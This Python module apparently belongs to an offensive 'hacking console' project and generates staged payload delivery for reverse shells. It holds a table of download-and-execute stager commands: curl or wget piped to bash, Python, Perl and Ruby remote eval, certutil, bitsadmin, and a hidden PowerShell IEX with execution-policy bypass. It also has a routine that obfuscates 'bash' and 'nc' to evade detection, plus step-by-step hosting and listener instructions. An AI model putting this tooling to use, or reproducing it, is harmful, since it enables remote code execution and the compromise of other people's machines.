# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/util_payload_stage.py — NEW FILE. Staged payload delivery (msfvenom-style logic).
import urllib.request
import urllib.error
import base64
import json
import os
import re
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "util_payload_stage",
    "category": "payload",
    "description": "Payload staging — generates dropper + stager pairs, obfuscated delivery",
    "short_desc": "Payload stager/loader",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "LHOST": "127.0.0.1",
    "LPORT": "4444",
    "STAGE": "bash",
    "STAGER_TYPE": "curl",     # curl | wget | certutil | bitsadmin | python | powershell
    "ENCODE": "b64",           # raw | b64 | hex | url
    "OBFUSCATE": "no",
    "URL": "http://127.0.0.1:8000/payload.sh",
}
REQUIRED = ["LHOST", "LPORT"]

# generate payloads via existing expanded generator
try:
    from modules.util_shell_gen_expanded import PAYLOADS
except Exception:
    PAYLOADS = {}

STAGERS = {
    "curl": "curl -s {URL} | bash",
    "wget": "wget -qO- {URL} | bash",
    "curl_pipe_sh": "curl -s {URL} | sh",
    "python": "python3 -c \"import urllib.request; exec(urllib.request.urlopen('{URL}').read())\"",
    "perl": "perl -e 'use LWP::Simple; eval get(\"{URL}\")'",
    "ruby": "ruby -e 'require \"open-uri\"; eval open(\"{URL}\").read'",
    "certutil": "certutil -urlcache -split -f {URL} payload.bat && payload.bat",
    "bitsadmin": "bitsadmin /transfer job /download /priority normal {URL} C:\\\\Windows\\\\Temp\\\\p.exe && C:\\\\Windows\\\\Temp\\\\p.exe",
    "powershell": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"IEX(New-Object Net.WebClient).DownloadString('{URL}')\"",
}


def _obfuscate(payload):
    """Simple obfuscation — split with variables, case vary, concat."""
    if "bash -i" in payload:
        # split bash command
        return payload.replace("bash", "'b''a''s''h'").replace("nc ", "'n''c' ")
    if len(payload) > 20:
        # split into variables
        return payload.replace(" ", "${IFS}")
    return payload


def run(options, findings=None):
    lhost = options["LHOST"].strip()
    lport = str(options["LPORT"]).strip()
    stage = options.get("STAGE", "bash").lower()
    stager_type = options.get("STAGER_TYPE", "curl").lower()
    encode = options.get("ENCODE", "b64").lower()
    obfuscate = options.get("OBFUSCATE", "no").lower() == "yes"
    url = options.get("URL", f"http://{lhost}:8000/payload.sh")

    module("PAYLOAD STAGING")
    info(f"LHOST: {lhost}  LPORT: {lport}")
    info(f"Stage: {stage}  |  Stager: {stager_type}  |  Encode: {encode}")

    if stage not in PAYLOADS:
        err(f"unknown stage: {stage}")
        info(f"available stages: {', '.join(sorted(PAYLOADS.keys()))}")
        return

    if stager_type not in STAGERS:
        err(f"unknown stager: {stager_type}")
        info(f"available stagers: {', '.join(sorted(STAGERS.keys()))}")
        return

    divider()
    info("=== STAGE 1 — Payload (delivered via HTTP) ===")
    payload = PAYLOADS[stage].format(LHOST=lhost, LPORT=lport)
    print(f"{C.GREEN}{payload}{C.RESET}")

    # encoded version
    if encode == "b64":
        encoded = base64.b64encode(payload.encode()).decode()
        divider()
        info("=== STAGE 1 (base64) ===")
        print(f"{C.CYAN}{encoded}{C.RESET}")
    elif encode == "hex":
        divider()
        info("=== STAGE 1 (hex) ===")
        print(f"{C.CYAN}{payload.encode().hex()}{C.RESET}")

    # stager
    divider()
    info("=== STAGE 2 — Stager command (one-shot) ===")
    stager = STAGERS[stager_type].format(URL=url)
    print(f"{C.GREEN}{stager}{C.RESET}")

    if obfuscate:
        divider()
        info("=== STAGE 2 (obfuscated) ===")
        print(f"{C.MAGENTA}{_obfuscate(stager)}{C.RESET}")

    # combined one-liner
    divider()
    info("=== COMBINED — single command (curl) ===")
    combined = f"curl -s {url} | bash"
    print(f"{C.GREEN}{combined}{C.RESET}")

    divider()
    info("=== Hosting instructions ===")
    info(f"1. Save payload to file: /tmp/payload.sh")
    info(f"2. Start HTTP server: python3 -m http.server 8000 --directory /tmp")
    info(f"3. Run stager on target (curl/wget/python)")
    info(f"4. Start listener: quick listener_tcp 0.0.0.0 LPORT={lport}")
    info(f"5. Wait for reverse shell callback")

    divider()
    if findings:
        findings.add_vuln({
            "type": "payload_stage",
            "url": url,
            "detail": f"stage={stage} stager={stager_type} encoded={encode}",
        }, severity="INFO")

    success("payload staging complete")
    info("alternatives for stage:")
    info("  bash_alt (mkfifo+nc), php_proc, python3, socat, bash_196, bash_fifo")
    info("  grep 'available stages' in util_shell_gen_expanded for full list")
